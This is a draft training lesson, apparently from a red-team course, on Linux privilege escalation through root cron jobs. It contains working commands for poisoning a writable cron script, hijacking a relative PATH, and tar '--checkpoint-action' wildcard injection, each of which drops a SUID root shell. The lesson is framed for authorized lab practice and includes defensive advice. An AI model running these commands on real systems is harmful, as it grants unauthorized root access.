---
title: Cron Jobs, PATH, and Wildcards
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [05-linux-privesc/01-methodology-and-linpeas]
tools: [pspy, crontab, tar]
lab-safe: yes
---

# Lesson 05.03 — Cron Jobs, PATH, and Wildcards

> After this lesson you can escalate by hijacking a root cron job three ways: a writable script, a relative/writable PATH, and a wildcard (tar) injection.

## 1. Concept

**Cron** runs scheduled tasks, often as root. If you can influence *what* a root cron job executes — by editing its script, by planting a binary earlier in its `PATH`, or by abusing a `*` wildcard it passes to a command — you run code as root.

Analogy: the night-shift robot (cron) follows a checklist. If you can edit the checklist, swap a tool it reaches for, or slip an extra instruction into a line, the robot does your bidding as root.

New terms (→ `GLOSSARY.md`): **cron**, **relative PATH**, **wildcard/`--checkpoint` injection**, **pspy**.

## 2. Why it matters

- **Defender's view:** cron scripts should be root-owned, non-writable, use absolute paths, and never run `tar *`/`chown *` in writable dirs. These are classic audit findings.
- **Attacker's view:** cron hijacks are reliable root — the job *will* run on schedule, no exploit reliability concerns.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `cat /etc/crontab; ls -la /etc/cron.*` | System cron jobs |
| `crontab -l` / `ls -la /var/spool/cron*` | Per-user crons |
| `pspy64` | See processes/cron fire without root |
| `ls -la /path/to/script.sh` | Check if the cron script is writable |
| `echo '<payload>' >> script.sh` | Poison a writable cron script |
| `echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > job` | Common SUID-drop payload |

## 4. Demonstration

**1) Writable cron script.** Crontab shows root runs `/opt/backup.sh` every minute, and it's writable:

```bash
cat /etc/crontab        # * * * * * root /opt/backup.sh
ls -la /opt/backup.sh   # -rwxrwxrwx ... www-data can write
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup.sh
# wait one minute, then:
/tmp/rootbash -p        # id → euid=0
```

**2) Relative PATH in a cron script.** The root script calls `backup` (no absolute path) and its `PATH` starts with a dir you can write:

```bash
cat /opt/backup.sh      # uses `tar` or `backup` with no full path
echo '/bin/bash -p' > /writable/backup && chmod +x /writable/backup
# cron runs YOUR backup as root on next tick
```

**3) Wildcard (tar) injection.** A root cron runs `tar czf /backup.tgz *` inside a dir you can write. tar treats filenames as options:

```bash
cd /the/wildcard/dir
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# on next cron tick, tar runs shell.sh as root
/tmp/rb -p
```

**Use pspy to see hidden crons** you can't read in crontab:

```bash
./pspy64            # watch for root commands firing on a schedule
```

What to notice: all three need the job to run *as root* and you to influence *what it runs*. pspy reveals jobs not visible in your crontab.

## 5. Hands-on practice

Target: *a lab box with a writable-cron scenario.*

1. Enumerate cron (`/etc/crontab`, `cron.*`) and run `pspy64`.
2. Identify a root job you can influence (writable script, relative binary, or wildcard dir).
3. Exploit the writable-script case to drop a SUID bash.
4. Reproduce the wildcard (tar `--checkpoint`) case if present.
5. Confirm root via `/tmp/rootbash -p`.

## 6. Verification

- [ ] I located a root cron job.
- [ ] I identified which of the three hijacks applies.
- [ ] I executed code as root via cron.
- [ ] I used pspy to observe the job firing.

## 7. Check yourself

1. What two conditions must hold for a cron privesc?
2. How does a relative PATH in a root script help you?
3. Why does `tar *` enable injection, and how?
4. What does pspy give you that `crontab -l` cannot?

(Answers at the bottom.)

## 8. Ethics and safety note

Poisoning a cron job executes your code as root on schedule — only on lab/authorized hosts. Remove dropped SUID binaries/payloads afterward if cleanup is required. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the cron entry, the hijack method, the payload, and proof to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add linux-privesc 05.03 (cron path wildcards)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Job never fires | Not actually scheduled/root | Confirm with pspy; check timing |
| Script not writable | Wrong target | Look for relative PATH or wildcard instead |
| Wildcard trick fails | Not tar, or absolute args | Check the exact command; chown/chmod `*` have their own tricks |
| SUID bash drops privs | Missing `-p` | `/tmp/rootbash -p` |

## Further reading

- GTFOBins (tar); HackTricks "Cron" and "Wildcards Spare tricks"; pspy README.

## Answers

1. The job runs as root (or a higher-priv user), and you can influence what it executes.
2. You plant a malicious binary of that name earlier in the writable PATH, so the root job runs yours.
3. `tar` interprets filenames beginning with `--` as options; crafted filenames inject `--checkpoint-action=exec=...` to run commands.
4. Visibility of jobs/processes you can't read in crontab (other users' crons, systemd timers) by watching them execute live.
